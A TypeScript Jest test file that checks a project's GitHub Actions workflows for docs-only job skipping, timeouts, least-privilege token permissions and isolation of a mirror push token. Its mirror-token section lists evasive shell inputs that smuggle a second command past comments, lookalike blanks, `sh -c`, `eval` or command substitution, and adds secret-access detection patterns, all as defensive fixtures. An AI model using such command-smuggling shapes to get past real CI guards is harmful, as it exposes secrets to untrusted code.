    const released = buildInputs(releaseBuildJob?.steps).find(input => 'cache-from' in input) ?? {};
    const written = buildInputs(dockerSteps()).find(input => 'cache-to' in input) ?? {};
    expect(String(written['cache-to'])).toContain('scope=docker-${{ matrix.arch }}');
    expect(released['cache-from']).toBe('type=gha,scope=docker-${{ matrix.arch }}');
    expect(released['cache-to']).toBeUndefined();
  });
});

/**
 * A pull request that changes only documentation skips the jobs that never read a Markdown file. What
 * matters is which jobs: `lint` and `test` hold checks and specs that read `docs/` and the changelog,
 * `test-postgres` runs a spec that reads docs/05, and `audit` may not carry a condition at all. So the
 * skip list is closed, and a job joins it through a decision here, after someone has checked what it reads.
 */
describe('ci.yml skips a documentation-only pull request past exactly the jobs that read no documentation', () => {
  type SkipStep = Step & { id?: string };
  type SkipJob = { needs?: string | string[]; if?: string; outputs?: Record<string, string>; steps?: SkipStep[] };
  const workflow = (): { jobs?: Record<string, SkipJob> } => workflowOf('ci.yml');
  const jobs = (): Record<string, SkipJob> => workflow().jobs ?? {};
  const needsOf = (name: string): string[] => ([] as string[]).concat(jobs()[name]?.needs ?? []);
  const SKIP = "needs.changes.outputs.docs_only != 'true'";
  const SKIPPED = ['chart', 'dashboard', 'docker', 'scripts-smoke'];
  const NEVER_SKIPPED = ['audit', 'changes', 'lint', 'test', 'test-postgres'];

  it('finds the jobs it names', () => {
    for (const name of [...SKIPPED, ...NEVER_SKIPPED, 'build', 'publish'])
      expect([name, name in jobs()]).toEqual([name, true]);
  });

  it('conditions exactly the skipped jobs, each on the classifier alone and after it', () => {
    const conditioned = Object.entries(jobs())
      .filter(([, job]) => job.if !== undefined && job.if.includes('needs.changes'))
      .map(([name]) => name)
      .sort();
    expect(conditioned).toEqual(SKIPPED);
    for (const name of SKIPPED) {
      expect([name, jobs()[name].if]).toEqual([name, SKIP]);
      expect([name, needsOf(name).includes('changes')]).toEqual([name, true]);
    }
  });

  it('never conditions a job that reads documentation, and starts those jobs with the run', () => {
    for (const name of NEVER_SKIPPED) expect([name, jobs()[name].if]).toEqual([name, undefined]);
    for (const name of ['audit', 'lint', 'test', 'test-postgres']) expect([name, needsOf(name)]).toEqual([name, []]);
  });

  // The image build waits for no gate: `publish` is where they are waited for. A `needs` on `build` or
  // `test-postgres` here would put the build back behind the slowest gate.
  it('starts the image build with the gates', () => {
    expect(needsOf('docker')).toEqual(['changes']);
  });

  // A job whose need is skipped is skipped with it, so neither carries a condition of its own: one could keep
  // the job running past a skipped gate.
  it('lets build and publish skip with the jobs they wait for', () => {
    expect(jobs().build.if).toBeUndefined();
    for (const name of ['dashboard', 'scripts-smoke', 'chart'])
      expect([name, needsOf('build').includes(name)]).toEqual([name, true]);
    expect(needsOf('publish')).toContain('docker');
  });

  it('classifies the changed paths with the tested script, for pull requests only', () => {
    const changes = jobs().changes;
    expect(changes.outputs).toEqual({ docs_only: '${{ steps.paths.outputs.docs_only }}' });
    const run = executableLinesConservative((changes.steps ?? []).find(step => step.id === 'paths')?.run ?? '');
    expect(run).toContain('./scripts/ci-docs-only.sh');
    expect(run).toContain('pull_request');
    // The merge commit and both its parents have to be in the checkout for the diff to exist.
    const checkout = (changes.steps ?? []).find(step => (step.uses ?? '').startsWith('actions/checkout'));
    expect((checkout?.with as { 'fetch-depth'?: unknown } | undefined)?.['fetch-depth']).toBe(2);
  });

  // The `paths` step run for real, in a repository whose HEAD is a merge commit the way actions/checkout
  // leaves one for a pull request: the base tip is its first parent and the pull request head its second.
  // What the step writes to GITHUB_OUTPUT is what the skipped jobs read, so a wrong answer is a skipped job.
  describe('the paths step, run in a merge commit', () => {
    const CLASSIFIER = fs.readFileSync(path.join(__dirname, '..', '..', 'scripts', 'ci-docs-only.sh'), 'utf8');
    const stepOf = (): string => (jobs().changes.steps ?? []).find(step => step.id === 'paths')?.run ?? '';
    const made: string[] = [];
    afterAll(() => made.forEach(dir => fs.rmSync(dir, { recursive: true, force: true })));

    // The user's own git configuration (signing, hooks, rename detection) has no say in a scratch repository.
    const isolated = { ...process.env, GIT_CONFIG_GLOBAL: os.devNull, GIT_CONFIG_NOSYSTEM: '1' };
    const git = (cwd: string, ...args: string[]): void => {
      const identity = ['-c', 'user.name=ci', '-c', 'user.email=ci@example.test', '-c', 'commit.gpgsign=false'];
      const result = spawnSync('git', [...identity, '-c', `core.hooksPath=${os.devNull}`, ...args], {
        cwd,
        encoding: 'utf8',
        env: isolated,
      });
      if (result.status !== 0) throw new Error(`git ${args.join(' ')}: ${result.stderr}`);
    };
    type Files = Record<string, string>;
    const commit = (repo: string, files: Files): void => {
      for (const [file, content] of Object.entries(files)) {
        fs.mkdirSync(path.dirname(path.join(repo, file)), { recursive: true });
        fs.writeFileSync(path.join(repo, file), content, { mode: file.endsWith('.sh') ? 0o755 : 0o644 });
      }
      git(repo, 'add', '--', ...Object.keys(files));
      git(repo, 'commit', '-q', '-m', 'change');
    };

    // `main` is what the base branch gained after the pull request branched, `pr` what the pull request
    // changes, `rename` a file the pull request moves.
    const mergeCommit = (opts: { main?: Files; pr?: Files; rename?: [string, string] }): string => {
      const root = fs.mkdtempSync(path.join(os.tmpdir(), 'openwa-changes-'));
      made.push(root);
      const repo = path.join(root, 'repo');
      fs.mkdirSync(repo);
      git(repo, 'init', '-q');
      git(repo, 'symbolic-ref', 'HEAD', 'refs/heads/main');
      commit(repo, {
        'docs/a.md': 'base\n',
        'README.md': 'base\n',
        'src/a.ts': 'base\n',
        'scripts/ci-docs-only.sh': CLASSIFIER,
      });
      git(repo, 'checkout', '-q', '-b', 'pr');
      if (opts.rename) {
        git(repo, 'mv', ...opts.rename);
        git(repo, 'commit', '-q', '-m', 'rename');
      }
      if (opts.pr) commit(repo, opts.pr);
      git(repo, 'checkout', '-q', 'main');
      if (opts.main) commit(repo, opts.main);
      git(repo, 'merge', '-q', '--no-ff', '-m', 'merge', 'pr');
      return repo;
    };

    // What the step wrote as `docs_only`, or undefined when it wrote nothing.
    const classify = (repo: string, event = 'pull_request', run = stepOf()): string | undefined => {
      const output = path.join(path.dirname(repo), 'output');
      fs.writeFileSync(output, '');
      spawnSync('bash', ['-e', '-c', run], {
        cwd: repo,
        encoding: 'utf8',
        env: { ...isolated, GITHUB_EVENT_NAME: event, GITHUB_OUTPUT: output },
      });
      const line = fs
        .readFileSync(output, 'utf8')
        .split('\n')
        .find(entry => entry.startsWith('docs_only='));
      return line?.slice('docs_only='.length);
    };

    const CHANGED = 'changed\n';
    const SLOW = 60_000;

    it(
      'reads a pull request that changes only documentation as documentation-only',
      () => {
        expect(classify(mergeCommit({ pr: { 'docs/a.md': CHANGED } }))).toBe('true');
        expect(classify(mergeCommit({ pr: { 'README.md': CHANGED } }))).toBe('true');
        expect(classify(mergeCommit({ pr: { 'docs/a b.md': CHANGED } }))).toBe('true');
      },
      SLOW,
    );

    it(
      'reads any code path, a renamed one included, as a code change',
      () => {
        expect(classify(mergeCommit({ pr: { 'src/a.ts': CHANGED } }))).toBe('false');
        expect(classify(mergeCommit({ pr: { 'docs/a.md': CHANGED, 'src/a.ts': CHANGED } }))).toBe('false');
        expect(classify(mergeCommit({ pr: { 'scripts/ci-docs-only.sh': `${CLASSIFIER}\n` } }))).toBe('false');
        // The code file is gone from its old path even though its content now sits under docs/.
        expect(classify(mergeCommit({ rename: ['src/a.ts', 'docs/b.md'] }))).toBe('false');
      },
      SLOW,
    );

    // What counts is what the pull request changes, whatever its base branch gained in the meantime.
    it(
      'reads the pull request, not the commits its base branch gained since it branched',
      () => {
        expect(classify(mergeCommit({ main: { 'src/a.ts': CHANGED }, pr: { 'docs/a.md': CHANGED } }))).toBe('true');
        expect(classify(mergeCommit({ main: { 'docs/a.md': CHANGED }, pr: { 'src/a.ts': CHANGED } }))).toBe('false');
      },
      SLOW,
    );

    it(
      'runs everything when it cannot tell',
      () => {
        const docsOnly = { pr: { 'docs/a.md': CHANGED } };
        // A push is never skipped, whatever its commit changes.
        expect(classify(mergeCommit(docsOnly), 'push')).toBe('false');
        // A pull request checkout that is not a merge commit.
        const root = fs.mkdtempSync(path.join(os.tmpdir(), 'openwa-changes-'));
        made.push(root);
        const repo = path.join(root, 'repo');
        fs.mkdirSync(repo);
        git(repo, 'init', '-q');
        commit(repo, { 'docs/a.md': 'base\n', 'scripts/ci-docs-only.sh': CLASSIFIER });
        expect(classify(repo)).toBe('false');
        // A classifier that cannot run still lets the step finish with an answer.
        const missing = mergeCommit(docsOnly);
        fs.rmSync(path.join(missing, 'scripts', 'ci-docs-only.sh'));
        expect(classify(missing)).toBe('false');
      },
      SLOW,
    );

    // Each edit is one a change could make to the step, and each has to give a wrong answer for the scenario
    // aimed at it, so that those scenarios are shown to be able to see it.
    it(
      'is seen when the step diffs the wrong commits, follows renames, reads lines, or starts from true',
      () => {
        const mutants: Array<{
          edit: [string, string];
          repo: () => string;
          event?: string;
          wrong: string | undefined;
        }> = [
          {
            edit: ['HEAD^1 HEAD', 'HEAD^2 HEAD'],
            repo: () => mergeCommit({ main: { 'src/a.ts': CHANGED }, pr: { 'docs/a.md': CHANGED } }),
            wrong: 'false',
          },
          {
            edit: [' --no-renames', ''],
            repo: () => mergeCommit({ rename: ['src/a.ts', 'docs/b.md'] }),
            wrong: 'true',
          },
          { edit: [' -z', ''], repo: () => mergeCommit({ pr: { 'docs/a.md': CHANGED } }), wrong: 'false' },
          {
            edit: ['docs_only=false', 'docs_only=true'],
            repo: () => mergeCommit({ pr: { 'docs/a.md': CHANGED } }),
            event: 'push',
            wrong: 'true',
          },
          {
            edit: [' || docs_only=false', ''],
            repo: () => {
              const repo = mergeCommit({ pr: { 'docs/a.md': CHANGED } });
              fs.rmSync(path.join(repo, 'scripts', 'ci-docs-only.sh'));
              return repo;
            },
            wrong: undefined,
          },
        ];
        for (const { edit, repo, event, wrong } of mutants) {
          const mutated = stepOf().replace(edit[0], edit[1]);
          expect([edit[0], mutated === stepOf()]).toEqual([edit[0], false]);
          expect([edit[0], classify(repo(), event, mutated)]).toEqual([edit[0], wrong]);
        }
      },
      SLOW,
    );
  });
});

/**
 * A job without `timeout-minutes` runs to GitHub's 360-minute default. A hung dashboard test run once
 * held its job for half an hour and still reported green, and a stalled apt mirror held another for
 * over an hour, so every job carries its own bound: a hang turns into a prompt red job instead.
 */
describe('every workflow job declares a bounded timeout', () => {
  type TimedWorkflow = { jobs?: Record<string, { 'timeout-minutes'?: unknown }> };
  const workflows = fs.readdirSync(workflowDir).filter(f => f.endsWith('.yml') || f.endsWith('.yaml'));
  const jobs = workflows.flatMap(file =>
    Object.entries((workflowOf(file) as TimedWorkflow).jobs ?? {}).map(([job, def]) => ({
      id: `${file}:${job}`,
      timeout: def['timeout-minutes'],
    })),
  );

  it('finds the jobs of every workflow', () => {
    expect(jobs.length).toBeGreaterThanOrEqual(30);
  });

  it('gives each job a timeout between 1 and 120 minutes', () => {
    const unbounded = jobs
      .filter(({ timeout }) => !(Number.isInteger(timeout) && (timeout as number) > 0 && (timeout as number) <= 120))
      .map(({ id, timeout }) => `${id} (${String(timeout)})`);
    expect(unbounded).toEqual([]);
  });
});

/**
 * An image pulled by digest is not found by its tag alone. The guard named only the tag, so it asked Docker
 * Hub again for the image the steps before it had pulled, and a 502 there failed the job.
 */
describe('the chart guard renders with the helm image the workflow steps pull', () => {
  const helmImages = (file: string): string[] => [
    ...new Set(fs.readFileSync(file, 'utf8').match(/alpine\/helm:[\w.@:-]+/g)),
  ];

  it.each(['ci.yml', 'release.yml'])('%s', file => {
    const pulled = helmImages(path.join(workflowDir, file));
    expect(pulled).toEqual([expect.stringMatching(/@sha256:[0-9a-f]{64}$/)]);
    expect(helmImages(path.join(__dirname, '..', '..', 'scripts', 'check-chart-behaviour.mjs'))).toEqual(pulled);
  });
});

/**
 * A job that names no `permissions` of its own inherits the workflow's block, and no job-level check sees
 * that: `contents: write` or `write-all` there would hand the token to every lint, test and build job of the
 * file, and a missing block falls back to the repository default, which may be read-write. Every workflow
 * therefore holds the block at `contents: read`, and the jobs that need more name it themselves, where the
 * allow-lists and job checks see it. A workflow that is added has to be added here.
 */
describe('every workflow holds the token at contents: read for the jobs that name no permissions', () => {
  type PermissionedWorkflow = { permissions?: Record<string, string> | string | null };
  const workflows = fs.readdirSync(workflowDir).filter(f => f.endsWith('.yml') || f.endsWith('.yaml'));
  const HELD: Record<string, string> = { contents: 'read' };
  const NAMED = [
    'ci.yml',
    'codeql.yml',
    'java-sdk-release.yml',
    'js-sdk-release.yml',
    'php-sdk-release.yml',
    'python-sdk-release.yml',
    'release.yml',
    'sdk-ci.yml',
    'security-scan.yml',
    'split-php-sdk.yml',
    'sync-upstream.yml',
  ];

  const grantProblems = (workflow: PermissionedWorkflow): string[] => {
    const held = workflow.permissions;
    if (held === undefined || held === null) return ['no workflow-level permissions block'];
    if (typeof held === 'string') return [`permissions: ${held}`];
    return [...new Set([...Object.keys(held), ...Object.keys(HELD)])].flatMap(scope => {
      const level = Object.hasOwn(held, scope) ? held[scope] : 'none';
      const wanted = Object.hasOwn(HELD, scope) ? HELD[scope] : 'none';
      return level === wanted ? [] : [`permission ${scope}: ${level}`];
    });
  };

  it('has every workflow of the repository named', () => {
    expect(workflows.slice().sort()).toEqual(NAMED);
  });

  it.each(NAMED)('%s: the workflow-level block is contents: read and nothing else', file => {
    expect(grantProblems(workflowOf(file) as PermissionedWorkflow)).toEqual([]);
  });

  it.each(['ci.yml', 'release.yml', 'js-sdk-release.yml'])('%s: refuses a block that grants more or none', file => {
    // `undefined` is a workflow that has no block.
    const copy = (permissions: PermissionedWorkflow['permissions']): string[] => {
      const workflow = JSON.parse(JSON.stringify(workflowOf(file))) as PermissionedWorkflow;
      if (permissions === undefined) delete workflow.permissions;
      else workflow.permissions = permissions;
      return grantProblems(workflow);
    };
    expect(copy({ contents: 'write' })).toEqual(['permission contents: write']);
    expect(copy({ contents: 'read', packages: 'write' })).toEqual(['permission packages: write']);
    expect(copy({ contents: 'read', 'id-token': 'write' })).toEqual(['permission id-token: write']);
    expect(copy('write-all')).toEqual(['permissions: write-all']);
    expect(copy('read-all')).toEqual(['permissions: read-all']);
    expect(copy(undefined)).toEqual(['no workflow-level permissions block']);
    expect(copy({})).toEqual(['permission contents: none']);
    // A scope held at none grants nothing, the same as one that is not named.
    expect(copy({ contents: 'read', packages: 'none' })).toEqual([]);
  });
});

/**
 * The dashboard's unit tests stalled for half an hour on a leaked timer and still reported green,
 * because node:test waits for the event loop to drain and nothing bounded it. The per-test timeout
 * turns that into a failure naming the file; the step timeout backstops a hang the runner cannot
 * attribute to a test.
 */
describe('the dashboard unit tests are bounded', () => {
  const dashboardScripts = (): Record<string, string> =>
    (
      JSON.parse(fs.readFileSync(path.join(__dirname, '..', '..', 'dashboard', 'package.json'), 'utf8')) as {
        scripts: Record<string, string>;
      }
    ).scripts;

  it('runs test:unit and test:cov with a per-test timeout, and test through test:unit', () => {
    const scripts = dashboardScripts();
    expect(scripts['test:unit']).toMatch(/--test-timeout=\d+/);
    expect(scripts['test:cov']).toMatch(/--test-timeout=\d+/);
    // --test-force-exit would hide the very leak the timeout exposes.
    expect(scripts['test:unit']).not.toContain('--test-force-exit');
    expect(scripts['test:cov']).not.toContain('--test-force-exit');
    expect(scripts.test).toBe('npm run test:unit');
  });

  type TimedStep = Step & { 'timeout-minutes'?: unknown };
  type TimedWorkflow = { jobs?: Record<string, { steps?: TimedStep[] }> };
  // One step runs the tests (via test:cov, which runs the full unit suite once with coverage),
  // and its bound is a number. Both readings, since each half is its own question: a step that
  // certainly runs them has to be there once, and every step the shell may run them in has to
  // carry the bound, or a second one written as `echo x<U+00A0>#; npm run test:cov` runs with none.
  const unitTestProblems = (workflow: TimedWorkflow): string[] => {
    const steps = Object.values(workflow.jobs ?? {}).flatMap(job => job.steps ?? []);
    const running = (read: (run: string) => string): TimedStep[] =>
      steps.filter(step => /npm run test:(?:cov|unit)\b/.test(read(step.run ?? '')));
    const found: string[] = [];
    const certain = running(executableLinesConservative).length;
    if (certain !== 1) found.push(`${certain} steps certainly run the unit tests, expected 1`);
    const may = running(executableLines);
    if (may.length > 1) found.push(`${may.length} steps may run the unit tests, expected 1`);
    for (const step of may) {
      if (typeof step['timeout-minutes'] !== 'number') found.push(`a step that may run the unit tests has no bound`);
    }
    return found;
  };

  it.each(['ci.yml', 'release.yml'])('%s bounds the dashboard unit test step', file => {
    expect(unitTestProblems(workflowOf(file))).toEqual([]);
  });

  it.each(['ci.yml', 'release.yml'])('%s: refuses a second unit test run or one that is not bounded', file => {
    const copy = (): TimedWorkflow => JSON.parse(JSON.stringify(workflowOf(file))) as TimedWorkflow;
    const dashboard = (workflow: TimedWorkflow): TimedStep[] => workflow.jobs?.dashboard?.steps ?? [];
    for (const blank of [...BLANK_LOOKALIKES, String.fromCharCode(0x2028)]) {
      const code = `U+${blank.charCodeAt(0).toString(16)}`;
      const second = copy();
      dashboard(second).push({ run: `echo x${blank}#; npm run test:cov` });
      expect([code, unitTestProblems(second)]).toEqual([
        code,
        ['2 steps may run the unit tests, expected 1', 'a step that may run the unit tests has no bound'],
      ]);
    }
    // The step that runs them, with its bound taken off, and with the command only named behind a `#`.
    const unbounded = copy();
    for (const step of dashboard(unbounded)) {
      if ((step.run ?? '').includes('npm run test:cov')) delete step['timeout-minutes'];
    }
    expect(unitTestProblems(unbounded)).toEqual(['a step that may run the unit tests has no bound']);
    const named = copy();
    for (const step of dashboard(named)) {
      if ((step.run ?? '').includes('npm run test:cov')) step.run = `echo x${BLANK_LOOKALIKES[0]}# npm run test:cov`;
    }
    expect(unitTestProblems(named)).toEqual(['0 steps certainly run the unit tests, expected 1']);
  });
});

/**
 * jest with one worker and node:test wait for every connection a failed test left open. A failed PostgreSQL
 * spec once held its job to the job's own limit that way, and GitHub reports such a job as cancelled. A bound
 * on the step reports it as failed. Forcing the exit instead would hide a leak in a run that passes.
 */
describe('the test steps a failed test can keep running are bounded', () => {
  type TimedWorkflow = { jobs?: Record<string, { steps?: (Step & { 'timeout-minutes'?: unknown })[] }> };
  const commands = [
    'npm run test:scripts',
    'npm run test:e2e',
    'node scripts/run-pg-specs.mjs',
    'npm run test:engine-real',
  ];

  it.each(['ci.yml', 'release.yml'].flatMap(file => commands.map(command => [file, command])))(
    '%s bounds the step that runs %s',
    (file, command) => {
      const workflow: TimedWorkflow = workflowOf(file);
      const steps = Object.values(workflow.jobs ?? {}).flatMap(job => job.steps ?? []);
      const bounds = steps.filter(step => step.run?.trim() === command).map(step => typeof step['timeout-minutes']);
      expect(bounds).toEqual(['number']);
    },
  );
});

/**
 * The PHP release and the mirror workflow push to the mirror with a personal access token. The SDK's
 * tests, and the dev dependencies they run, execute in a job of their own that holds no secret, and the
 * job that pushes takes a fresh checkout, installs nothing and runs only git, with hooks switched off.
 * Each rule is read over every command position of a line and over the job's own environment, not only
 * the first word of a step: `cd sdk/php && composer install` and a token set at job level are the usual
 * shapes of the mistake.
 */
describe.each([
  ['php-sdk-release.yml', 'release'],
  ['split-php-sdk.yml', 'split'],
])('%s keeps the mirror token away from the SDK test run', (file, pusher) => {
  type PhpJob = { needs?: string | string[]; env?: unknown; steps?: Step[] };
  const jobs = (): Record<string, PhpJob> => (workflowOf(file) as unknown as { jobs: Record<string, PhpJob> }).jobs;
  // Exact unless a check is that something IS run, which passes the conservative reading.
  const runsOf = (job: PhpJob, read: (run: string) => string = executableLines): string =>
    (job.steps ?? []).map(step => read(step.run ?? '')).join('\n');
  const TOKEN = 'PHP_SDK_SPLIT_TOKEN';
  const workflowEnv = (): unknown => (workflowOf(file) as unknown as { env?: unknown }).env;
  // The whole job and the workflow's env: a token in the job's container, services or outputs counts too.
  const usesToken = (job: PhpJob): boolean => JSON.stringify([workflowEnv(), job]).includes(TOKEN);
  // Any secret but the run's own token: `secrets['X']` and `toJSON(secrets)` hand the job the mirror token as well.
  const ANY_SECRET = /\bsecrets(?:\.(?!GITHUB_TOKEN\b)|\s*\[|\s*\))/;
  const holdsSecret = (job: PhpJob): boolean => ANY_SECRET.test(JSON.stringify([workflowEnv(), job]));
  // What the job that holds the token may run: git, echo, `exit` and the shell's own words for an `if` or a
  // `case`. A wrapper (`timeout`, `sudo`), a shell (`sh -c`), an interpreter or a path puts its own word in
  // the list, so it is refused whatever it launches: this is a list of what is allowed, not of what is
  // known to be bad.
  const ALLOWED = new Set(['set', '[', '[[', 'echo', 'exit', 'fi', 'esac', 'git']);
  const FLOW = new Set(['if', 'then', 'else', 'elif', '!', '{', '}', 'case', 'in']);
  const unquote = (word: string): string => word.replace(/^[\\"'$]+|["']+$/g, '');
  // Every command of a run, at every position of a line: after `&&`, `;`, `|`, `&` or a parenthesis,
  // behind assignments and the flow words of an `if`, with a continued line joined and a redirection such as
  // `2>&1` not read as a `&`. A command substitution is a command of its own wherever it sits, quoted or
  // not; what is left of a quoted string is no command, so a `;` inside an echoed message splits nothing.
  const commands = (run: string): string[] => {
    let text = run.replace(/\\\n/g, ' ');
    const nested: string[] = [];
    for (let found = true; found;) {
      found = false;
      text = text.replace(
        /\$\(([^()]*)\)|`([^`]*)`/g,
        (_whole, parens: string | undefined, ticks: string | undefined) => {
          nested.push(parens ?? ticks ?? '');
          found = true;
          return ' ';
        },
      );
    }
    return [text, ...nested]
      .flatMap(part => part.split('\n'))
      .map(line =>
        line
          .replace(/"(?:[^"\\]|\\.)*"|'[^']*'/g, ' ')
          .replace(/\d*[<>]&\d*-?/g, ' ')
          .replace(/&>>?/g, '>')
          .replace(/^\s*[^\s()]+\)/, ' '),
      )
      .flatMap(line => line.split(/&&|\|\||[;|&()]/))
      .map(segment => {
        const words = segment.trim().split(/\s+/).filter(Boolean);
        while (words.length > 0 && (/^[A-Za-z_]\w*=/.test(words[0]) || FLOW.has(words[0]))) words.shift();
        return unquote(words[0] ?? '');
      })
      .filter(Boolean);
  };
  const refused = (run: string): string[] => commands(run).filter(word => !ALLOWED.has(word));

  it('runs the tests in a job that holds no token, and the push in a job that needs it', () => {
    const entries = Object.entries(jobs());
    const testersBy = (read: (run: string) => string): string[] =>
      entries.filter(([, job]) => /\bphpunit\b/.test(runsOf(job, read))).map(([name]) => name);
    // A job that receives any secret (`secrets['X']`, `toJSON(secrets)`) holds the mirror token as well.
    const pushers = entries.filter(([, job]) => usesToken(job) || holdsSecret(job));
    // The job runs it, and no other job may: the first needs a run that is certain, the second any text the
    // shell may run.
    expect(testersBy(executableLinesConservative)).toEqual(['test']);
    expect(testersBy(executableLines)).toEqual(['test']);
    expect(pushers.map(([name]) => name)).toEqual([pusher]);
    expect(usesToken(jobs().test)).toBe(false);
    expect(holdsSecret(jobs().test)).toBe(false);
    expect([jobs()[pusher].needs].flat()).toContain('test');
  });

  it('runs nothing but git and echo, at any command position, in the job that holds the token', () => {
    const run = runsOf(jobs()[pusher]);
    // Non-vacuity: the job does run commands, and the reader finds them.
    expect(commands(run)).toContain('git');
    expect(refused(run)).toEqual([]);
  });

  it('uses no action but the checkout in the job that holds the token', () => {
    const uses = (jobs()[pusher].steps ?? []).map(step => step.uses).filter(Boolean) as string[];
    expect(uses.length).toBeGreaterThan(0);
    expect(uses.filter(action => !/^actions\/checkout@[0-9a-f]{40}$/.test(action))).toEqual([]);
  });

  it('names core.hooksPath on the push that carries the token', () => {
    const pushesBy = (read: (run: string) => string): string[] =>
      runsOf(jobs()[pusher], read)
        .split('\n')
        .filter(line => /\bgit\b.*\bpush\b/.test(line));
    // The mirror workflow pushes with the URL on a continuation line, so the line is the `git push`.
    expect(pushesBy(executableLinesConservative).length).toBeGreaterThan(0);
    for (const line of pushesBy(executableLines)) expect(line).toContain('core.hooksPath=/dev/null');
  });

  it('refuses every shape that runs Composer, PHP or a project script, and allows what the job runs', () => {
    for (const line of [
      'cd sdk/php && composer install --no-interaction',
      'php -v',
      '(cd sdk/php; phpunit)',
      'x=1 ./vendor/bin/phpunit',
      'sudo -n composer.phar update',
      './scripts/anything.sh',
      'timeout 60 composer install',
      'timeout -s KILL 60 composer install',
      'sudo -u runner composer install',
      'sh -c "composer install"',
      'bash -lc "composer install"',
      "sh -ec 'composer install'",
      '/bin/sh -c "composer install"',
      'bash --noprofile -c "composer install"',
      'echo composer install | sh',
      'if true; then composer install; fi',
      '{ php -v; }',
      'sleep 1 & composer install',
      'eval composer install',
      '! composer install',
      '"composer" install',
      'php8.2 -v',
      'bash ./scripts/anything.sh',
      'bash "$GITHUB_WORKSPACE/scripts/x.sh"',
      'source ./scripts/x.sh',
      '. ./scripts/x.sh',
      'node sdk/javascript/scripts/smoke.mjs',
      'make -C sdk/php test',
      '$(which composer) install',
      'x=$(true)#; composer install',
      'ionice -c3 composer install',
    ]) {
      expect(refused(line)).not.toEqual([]);
    }
    for (const line of [
      'git push origin main',
      'echo "must run from a php-sdk-v* tag"',
      'echo phpstorm',
      'git -c core.hooksPath=/dev/null push',
      'SPLIT_SHA="$(git subtree split --prefix=sdk/php HEAD)"',
      'echo "Mirrored sdk/php -> rmyndharis/openwa-php@main"',
      'if git ls-remote --tags --exit-code "$MIRROR" "refs/tags/${VERSION}" >/dev/null 2>&1; then',
      'git -c core.hooksPath=/dev/null push --force \\\n  "https://x@github.com/o/r.git" \\\n  "${SHA}:refs/heads/main"',
    ]) {
      expect(refused(line)).toEqual([]);
    }
    expect(usesToken({ env: { SPLIT: `\${{ secrets.${TOKEN} }}` }, steps: [] })).toBe(true);
    expect(usesToken({ steps: [{ run: 'x', env: { SPLIT: `\${{ secrets.${TOKEN} }}` } }] })).toBe(true);
    expect(usesToken({ steps: [{ run: 'x', with: { token: `\${{ secrets.${TOKEN} }}` } }] })).toBe(true);
    expect(usesToken({ steps: [{ run: 'x' }] })).toBe(false);
    // A job that is handed every secret holds the mirror token, though its text never names it.
    expect(holdsSecret({ env: { ALL: '${{ toJSON(secrets) }}' }, steps: [{ run: 'composer install' }] })).toBe(true);
    expect(holdsSecret({ steps: [{ run: 'x', env: { T: "${{ secrets['X'] }}" } }] })).toBe(true);
    expect(holdsSecret({ steps: [{ run: 'x', env: { T: '${{ secrets.GITHUB_TOKEN }}' } }] })).toBe(false);
  });
});

/**
 * release.yml serializes every tag run in one group, so two runs never interleave the channel reads and the
 * re-points of X.Y and `latest`. GitHub keeps one pending run per group by default and cancels it when another
 * is queued, so a third tag drops the waiting release; the workflow has to say that rather than promise a queue.
 */
describe('release.yml runs one release at a time and states its pending limit', () => {
  type ReleaseWorkflow = {
    concurrency?: { group?: string; 'cancel-in-progress'?: boolean | string; queue?: string };
  };
  const release = (): ReleaseWorkflow => workflowOf('release.yml') as ReleaseWorkflow;

  it('uses one literal group and never cancels the running release', () => {
    expect(release().concurrency?.group).toBe('release');
    expect(release().concurrency?.['cancel-in-progress']).toBe(false);
  });

  it('names the one pending run the group holds, unless the group queues every run', () => {
    if (release().concurrency?.queue === 'max') return;
    const text = fs.readFileSync(path.join(workflowDir, 'release.yml'), 'utf8');
    const header = text.slice(0, text.search(/^concurrency:/m));
    expect(header).toMatch(/at most one pending run/);
    expect(header).not.toMatch(/global queue/);
  });
});
